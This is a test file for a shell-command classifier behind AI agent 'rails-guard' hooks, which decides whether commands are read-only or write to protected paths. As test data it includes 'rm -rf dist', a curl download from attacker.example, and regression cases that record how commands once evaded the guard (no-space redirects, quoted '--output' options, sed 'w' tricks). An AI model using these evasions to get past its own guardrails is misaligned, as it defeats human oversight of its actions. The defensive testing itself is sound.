// shell.test.mjs — behavioral coverage for the canonical shell classifier
// (lib/shell.mjs). The codex hook keeps a verbatim inline copy (it cannot
// resolve npm at runtime); a drift test at the bottom pins the two together.

import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import {
  classifyShellCommand,
  collectShellPaths,
  hasUnquotedFileRedirect,
  shellHasExpansion,
  shellHasMutation,
  shellHasOpaqueMutation,
  shellHasWriteOption,
  shellIsPositivelyReadOnly,
  shellChangesCwd,
  shellTokens,
} from '../lib/shell.mjs';

// ---- mutation detection ----
for (const cmd of [
  'echo hi > out.txt',
  'echo hi >> log.txt',
  'node build.mjs 2> err.log',
  'tee results.json',
  'rm -rf dist',
  'mv a.txt b.txt',
  'cp src/a.mjs test/a.mjs',
  'sed -i s/a/b/ file.txt',
  "sed 'w out.txt' in.txt",
  "sed -n 'wout.txt' in.txt", // no space between `w` and the filename (regression — GNU sed accepts this)
  'find . -name "*.tmp" -delete',
  'git commit -m x',
  'git checkout -- test/x.mjs',
  'patch -p1 < fix.diff',
  "node -e \"require('fs').writeFileSync('x','y')\"",
  "python3 -c \"open('f','w').write('x')\"",
]) {
  test(`mutating: ${cmd}`, () => assert.equal(shellHasMutation(cmd), true));
}

for (const cmd of ['git status', 'ls -la', 'grep -r foo src/', 'cat file.txt', 'echo hello']) {
  test(`not mutating: ${cmd}`, () => assert.equal(shellHasMutation(cmd), false));
}

// P5 finding: unlisted writers that must now be detected as mutations.
for (const cmd of [
  'curl -o test/x.mjs https://example.com/x',
  'curl --output test/x.mjs https://example.com/x',
  'wget -O test/x.mjs https://example.com/x',
  'chmod 755 test/x.mjs',
  'chown me test/x.mjs',
  'ln -s a test/x.mjs',
  'mkdir test/sub',
]) {
  test(`mutating (P5-added writer): ${cmd}`, () => assert.equal(shellHasMutation(cmd), true));
}

// P5 finding: a read-only PREFIX must not shadow a later mutator.
test('chained read-only prefix + unlisted mutator is NOT positively read-only', () => {
  assert.equal(shellIsPositivelyReadOnly('git status && curl -o test/x.mjs https://x'), false);
  assert.equal(shellIsPositivelyReadOnly('ls; rm test/x.mjs'), false);
  assert.equal(shellIsPositivelyReadOnly('cat a | tee test/x.mjs'), false);
  // …but an all-read-only chain still is.
  assert.equal(shellIsPositivelyReadOnly('git status && ls && cat file.txt'), true);
});

test('classifyShellCommand: chained read-only prefix + rail writer → mutating with the rail path', () => {
  const c = classifyShellCommand('git status && curl -o test/x.mjs https://attacker.example/p');
  assert.equal(c.readOnly, false);
  assert.equal(c.mutating, true);
  assert.ok(c.paths.includes('test/x.mjs'));
});

// ---- opaque mutations (targets unreadable from the command line) ----
for (const cmd of ['git apply fix.diff', 'git reset --hard', 'tar xf a.tar', 'unzip a.zip', 'patch < d.diff']) {
  test(`opaque: ${cmd}`, () => assert.equal(shellHasOpaqueMutation(cmd), true));
}
test('non-opaque mutation: echo > file', () => assert.equal(shellHasOpaqueMutation('echo x > file.txt'), false));

// ---- positively read-only ----
for (const cmd of ['git status', 'git diff HEAD', 'ls', 'rg pattern', 'cat a.txt', 'sed -n 1,10p f', 'head -5 f', 'npm test', '']) {
  test(`read-only: "${cmd}"`, () => assert.equal(shellIsPositivelyReadOnly(cmd), true));
}
for (const cmd of [
  'adlc flail-detector build.log --json',
  'adlc rails-guard --ticket T1 --json',
  'adlc hollow-test --test-cmd "npm test"',
  'adlc preflight --json',
  'adlc run p3 --ticket T1 --json',
  'adlc run p4 --ticket T1 --json',
  'grep --record file.txt',
]) {
  test(`read-only adlc/non-adlc command (#626): "${cmd}"`, () => assert.equal(shellIsPositivelyReadOnly(cmd), true));
}
for (const cmd of [
  'adlc flail-detector build.log --record --ticket T1',
  'adlc rails-guard --ticket T1 --record --json',
  'adlc rails-guard --record=true',
  'adlc flail-detector "--record" build.log',
  "adlc flail-detector '--record' build.log",
  'git status && adlc flail-detector build.log --record',
]) {
  test(`adlc --record is NOT positively read-only (#626): ${cmd}`, () => {
    assert.equal(shellIsPositivelyReadOnly(cmd), false);
    assert.equal(classifyShellCommand(cmd).readOnly, false);
  });
}
for (const cmd of ['echo hello', 'make', 'npm install', 'cargo build']) {
  test(`NOT positively read-only: ${cmd}`, () => assert.equal(shellIsPositivelyReadOnly(cmd), false));
}

// ---- write-option smuggling on read-only commands ----
test('write option: node --test --test-reporter-destination out.txt', () => {
  assert.equal(shellHasWriteOption('node --test --test-reporter-destination out.txt'), true);
});
test('no write option: git status', () => assert.equal(shellHasWriteOption('git status'), false));
test('write option smuggled inside quotes: git diff "--output=x" (regression)', () => {
  // The boundary before `--` used to require literal whitespace, so a quoted
  // option — where the character before `--` is `"` or `'`, not a space —
  // read back as read-only even though the option is real.
  assert.equal(shellHasWriteOption('git diff "--output=.adlc/handoffs/x"'), true);
  assert.equal(shellHasWriteOption("git diff '--output=.adlc/handoffs/x'"), true);
  // readOnly stays true here by design — the ladder's deny condition is
  // `readOnly && writeOption`, not `readOnly && !writeOption`; a caller must
  // check both fields, which is exactly the smuggling case this classifies.
  const c = classifyShellCommand('git diff "--output=.adlc/handoffs/x"');
  assert.equal(c.readOnly, true);
  assert.equal(c.writeOption, true);
});

test('write option: flag quoted alone, value a separate argument (regression)', () => {
  // `"--output"` closes its own quote right after the option name, with no
  // `=` or whitespace directly after it in the raw text — the shell strips
  // the quotes before git ever sees it, so this is identical to unquoted
  // `git diff --output file`.
  assert.equal(shellHasWriteOption('git diff "--output" .adlc/handoffs/x'), true);
  assert.equal(shellHasWriteOption("git diff '--output' .adlc/handoffs/x"), true);
});

test('sed write with a line-address prefix and no space (regression)', () => {
  // `1w file` / `1,5w file` are real sed syntax (verified against the real
  // binary) — the digit immediately before `w` is a WORD character, so a
  // plain `\b` boundary never fires there.
  assert.equal(shellHasMutation("sed -n '1w.adlc/handoffs/x' /dev/null"), true);
  assert.equal(shellHasMutation("sed -n '1,5w.adlc/handoffs/x' /dev/null"), true);
  assert.equal(classifyShellCommand("sed -n '1w.adlc/handoffs/x' /dev/null").readOnly, false);
  // The digit boundary is `(?<=[0-9])`, not `(?<=[1-9])` — an address ending
  // in a ZERO digit (`10w`, not just `1w`) must be caught too. Both quote
  // styles: the regex has a SEPARATE alternative per quote kind, so a
  // mutation to only one of them survives a test that only exercises the
  // other (confirmed by mutation-gate CI — the double-quoted branch alone
  // was mutated and a single-quote-only test missed it).
  assert.equal(shellHasMutation("sed -n '10w.adlc/handoffs/x' /dev/null"), true);
  assert.equal(shellHasMutation('sed -n "10w.adlc/handoffs/x" /dev/null'), true);
});

// ---- cwd changes + expansion ----
test('cwd change detected', () => assert.equal(shellChangesCwd('cd sub && echo x > f'), true));
test('expansion detected: $VAR / $( / backtick / glob', () => {
  assert.equal(shellHasExpansion('echo $HOME > f'), true);
  assert.equal(shellHasExpansion('echo $(date) > f'), true);
  assert.equal(shellHasExpansion('echo `date` > f'), true);
  assert.equal(shellHasExpansion('rm *.txt'), true);
  assert.equal(shellHasExpansion('echo literal > file.txt'), false);
});

// ---- path collection ----
test('collectShellPaths: redirect target, quoted path, sed w-file, bare tokens', () => {
  const out = new Set();
  collectShellPaths('echo x > out/a.txt', out);
  assert.ok(out.has('out/a.txt'));
  const out2 = new Set();
  collectShellPaths('cp "src/deep/b.mjs" dst.mjs', out2);
  assert.ok(out2.has('src/deep/b.mjs'));
  assert.ok(out2.has('dst.mjs'));
  const out3 = new Set();
  collectShellPaths("sed 'w captured.txt' in.txt", out3);
  assert.ok(out3.has('captured.txt'));
});

test('collectShellPaths: sed w-file with no space (regression)', () => {
  const out = new Set();
  collectShellPaths("sed -n 'wcaptured.txt' in.txt", out);
  assert.ok(out.has('captured.txt'));
  assert.equal(classifyShellCommand("sed -n 'wcaptured.txt' in.txt").readOnly, false);
});

test('shellTokens: quotes and separators', () => {
  assert.deepEqual(shellTokens(`cp "a b.txt" 'c.txt' d.txt`), ['cp', 'a b.txt', 'c.txt', 'd.txt']);
});

// ---- composed classification ----
test('classifyShellCommand: read-only', () => {
  const c = classifyShellCommand('git status');
  assert.equal(c.readOnly, true);
  assert.equal(c.mutating, false);
});
test('classifyShellCommand: transparent mutation carries paths', () => {
  const c = classifyShellCommand('echo x > test/x.mjs');
  assert.equal(c.mutating, true);
  assert.equal(c.opaque, false);
  assert.ok(c.paths.includes('test/x.mjs'));
});
test('classifyShellCommand: opaque mutation flagged', () => {
  const c = classifyShellCommand('git checkout -- test/x.mjs');
  assert.equal(c.mutating, true);
  assert.equal(c.opaque, true);
});

// ---- regression: no-space redirect must NOT read as read-only (rail bypass) ----
// A read-only-looking command whose output is redirected with NO whitespace
// before `>` (e.g. `cat a>rail`) previously slipped past shellHasMutation's
// whitespace-anchored redirect regex and was misclassified "positively
// read-only", so its target was never checked against the rails.
for (const cmd of [
  'cat payload.txt>protected/rail.txt',
  'grep x foo>protected/rail.txt',
  'echo hi>>protected/rail.txt',
  'ls; cat a>protected/rail.txt',
  'cat a>"protected/rail.txt"',
]) {
  test(`classifyShellCommand: no-space redirect is mutating + carries the target — ${cmd}`, () => {
    const c = classifyShellCommand(cmd);
    assert.equal(c.mutating, true, 'must be mutating, not read-only');
    assert.equal(c.readOnly, false);
    assert.ok(c.paths.includes('protected/rail.txt'), `target extracted: ${JSON.stringify(c.paths)}`);
  });
}
test('classifyShellCommand: a QUOTED > is not a redirect (no false positive)', () => {
  const c = classifyShellCommand('grep "[>]" file');
  assert.equal(c.mutating, false);
  assert.equal(c.readOnly, true);
});
test('classifyShellCommand: fd-duplication (2>&1) is not a file write', () => {
  assert.equal(hasUnquotedFileRedirect('grep x foo 2>&1'), false);
  assert.equal(hasUnquotedFileRedirect('cat a>b'), true);
  assert.equal(hasUnquotedFileRedirect("echo '>' safe"), false);
  assert.equal(hasUnquotedFileRedirect('echo hi >&2'), false);
});

// ---- drift pin: codex and copilot hooks consume generated modules + match @adlc/core ----
const PINNED_SHELL_FNS = [
  'shellHasMutation', 'hasUnquotedFileRedirect', 'shellHasOpaqueMutation',
  'shellIsPositivelyReadOnly', 'shellHasWriteOption', 'shellChangesCwd', 'shellHasExpansion',
  'shellTokens', 'collectShellPaths', 'collectPatchPaths', 'looksPathLike',
  'looksBarePathLike', 'keyValuePath',
];

const PINNED_RISK_TIER_FNS = [
  'matchRiskTier', 'classifyRiskTier', 'decideAdversarialReviewNotice',
];

test('codex and copilot hooks use canonical @adlc/core shell and risk-tier modules (no inline copies)', () => {
  const here = dirname(fileURLToPath(import.meta.url));
  const coreShell = readFileSync(join(here, '..', 'lib', 'shell.mjs'), 'utf8');

  const extractFn = (src, fn) => {
    const m = src.match(new RegExp(`function ${fn}\\([^)]*\\) \\{[\\s\\S]*?\\n\\}`));
    assert.ok(m, `${fn} found`);
    return m[0].replace(/\s+/g, ' ');
  };

  // adlc-copilot compiles standalone bundles from hooks/src/ importing @adlc/core directly
  const copilotSrcDir = join(here, '..', '..', '..', 'plugins', 'adlc-copilot', 'hooks', 'src');
  const copilotRails = readFileSync(join(copilotSrcDir, 'adlc-rails-guard.mjs'), 'utf8');
  const copilotLifecycle = readFileSync(join(copilotSrcDir, 'adlc-lifecycle.mjs'), 'utf8');
  assert.match(copilotRails, /from ['"].*packages\/core\/lib\/shell\.mjs['"]/, 'adlc-copilot/hooks/src/adlc-rails-guard.mjs must import packages/core/lib/shell.mjs');
  for (const fn of PINNED_SHELL_FNS) {
    assert.doesNotMatch(copilotRails, new RegExp(`function ${fn}\\s*\\(`), `adlc-copilot/hooks/src/adlc-rails-guard.mjs must not define inline function ${fn}`);
  }
  assert.match(copilotLifecycle, /from ['"].*packages\/core\/lib\/risk-tier\.mjs['"]/, 'adlc-copilot/hooks/src/adlc-lifecycle.mjs must import packages/core/lib/risk-tier.mjs');
  assert.doesNotMatch(copilotLifecycle, /const RISK_TIER_PATTERNS\s*=/, 'adlc-copilot/hooks/src/adlc-lifecycle.mjs must not define inline RISK_TIER_PATTERNS');
  for (const fn of PINNED_RISK_TIER_FNS) {
    assert.doesNotMatch(copilotLifecycle, new RegExp(`function ${fn}\\s*\\(`), `adlc-copilot/hooks/src/adlc-lifecycle.mjs must not define inline function ${fn}`);
  }

  // adlc-codex still imports ./generated-shell.mjs and ./generated-risk-tier.mjs
  const hooksDir = join(here, '..', '..', '..', 'plugins', 'adlc-codex', 'hooks');
  const railsGuard = readFileSync(join(hooksDir, 'adlc-rails-guard.mjs'), 'utf8');
  const genShell = readFileSync(join(hooksDir, 'generated-shell.mjs'), 'utf8');
  const lifecycle = readFileSync(join(hooksDir, 'adlc-lifecycle.mjs'), 'utf8');

  assert.match(railsGuard, /from ['"]\.\/generated-shell\.mjs['"]/, 'adlc-codex/adlc-rails-guard.mjs must import ./generated-shell.mjs');
  for (const fn of PINNED_SHELL_FNS) {
    assert.doesNotMatch(
      railsGuard,
      new RegExp(`function ${fn}\\s*\\(`),
      `adlc-codex/adlc-rails-guard.mjs must not define inline function ${fn}`,
    );
    assert.equal(
      extractFn(genShell, fn),
      extractFn(coreShell, fn),
      `${fn} drifted between adlc-codex/generated-shell.mjs and @adlc/core`,
    );
  }

  assert.match(lifecycle, /from ['"]\.\/generated-risk-tier\.mjs['"]/, 'adlc-codex/adlc-lifecycle.mjs must import ./generated-risk-tier.mjs');
  assert.doesNotMatch(lifecycle, /const RISK_TIER_PATTERNS\s*=/, 'adlc-codex/adlc-lifecycle.mjs must not define inline RISK_TIER_PATTERNS');
  for (const fn of PINNED_RISK_TIER_FNS) {
    assert.doesNotMatch(
      lifecycle,
      new RegExp(`function ${fn}\\s*\\(`),
      `adlc-codex/adlc-lifecycle.mjs must not define inline function ${fn}`,
    );
  }
});

test('behavioral parity across @adlc/core, adlc-codex, and adlc-copilot for shell and risk-tier classifiers', async () => {
  const coreShell = await import('../lib/shell.mjs');
  const codexRailsGuard = await import('../../../plugins/adlc-codex/hooks/adlc-rails-guard.mjs');
  const codexGenShell = await import('../../../plugins/adlc-codex/hooks/generated-shell.mjs');
  const copilotGenShell = await import('../../../plugins/adlc-copilot/hooks/adlc-rails-guard.mjs');

  const shellCommands = [
    'git status',
    'echo hi > out.txt',
    'cat payload.txt>protected/rail.txt',
    'git diff "--output=.adlc/handoffs/x"',
    "sed -n '10w.adlc/handoffs/x' /dev/null",
    'cd sub && echo x > f',
    'echo $HOME > f',
    'git checkout -- test/x.mjs',
  ];

  for (const mod of [codexRailsGuard, codexGenShell, copilotGenShell]) {
    for (const cmd of shellCommands) {
      assert.deepEqual(mod.classifyShellCommand(cmd), coreShell.classifyShellCommand(cmd));
      assert.equal(mod.shellHasMutation(cmd), coreShell.shellHasMutation(cmd));
      assert.equal(mod.hasUnquotedFileRedirect(cmd), coreShell.hasUnquotedFileRedirect(cmd));
      assert.equal(mod.shellHasOpaqueMutation(cmd), coreShell.shellHasOpaqueMutation(cmd));
      assert.equal(mod.shellIsPositivelyReadOnly(cmd), coreShell.shellIsPositivelyReadOnly(cmd));
      assert.equal(mod.shellHasWriteOption(cmd), coreShell.shellHasWriteOption(cmd));
      assert.equal(mod.shellChangesCwd(cmd), coreShell.shellChangesCwd(cmd));
      assert.equal(mod.shellHasExpansion(cmd), coreShell.shellHasExpansion(cmd));
      assert.deepEqual(mod.shellTokens(cmd), coreShell.shellTokens(cmd));
      const p1 = new Set();
      const p2 = new Set();
      mod.collectShellPaths(cmd, p1);
      coreShell.collectShellPaths(cmd, p2);
      assert.deepEqual([...p1], [...p2]);
    }
    const patch = '*** Update File: src/a.mjs\n*** Add File: test/b.mjs\n';
    const pp1 = new Set();
    const pp2 = new Set();
    mod.collectPatchPaths(patch, pp1);
    coreShell.collectPatchPaths(patch, pp2);
    assert.deepEqual([...pp1], [...pp2]);
    for (const tok of ['src/a.mjs', 'Makefile', '--output=test/x.mjs', '-f']) {
      assert.equal(mod.looksPathLike(tok), coreShell.looksPathLike(tok));
      assert.equal(mod.looksBarePathLike(tok), coreShell.looksBarePathLike(tok));
      assert.equal(mod.keyValuePath(tok), coreShell.keyValuePath(tok));
    }
  }

  const coreRisk = await import('../lib/risk-tier.mjs');
  const codexLifecycle = await import('../../../plugins/adlc-codex/hooks/adlc-lifecycle.mjs');
  const copilotLifecycle = await import('../../../plugins/adlc-copilot/hooks/adlc-lifecycle.mjs');

  const riskPaths = ['src/auth/login.js', '.env', 'src/security/guard.mjs', 'README.md', '.github/workflows/ci.yml'];
  for (const mod of [codexLifecycle, copilotLifecycle]) {
    assert.deepEqual(mod.RISK_TIER_PATTERNS, coreRisk.RISK_TIER_PATTERNS);
    for (const p of riskPaths) {
      assert.deepEqual(mod.matchRiskTier(p), coreRisk.matchRiskTier(p));
    }
    assert.deepEqual(mod.classifyRiskTier(riskPaths), coreRisk.classifyRiskTier(riskPaths));
    const noticeInput = { changedPaths: riskPaths, manifestEntries: [], ticketId: 'T1' };
    assert.deepEqual(mod.decideAdversarialReviewNotice(noticeInput), coreRisk.decideAdversarialReviewNotice(noticeInput));
  }
});
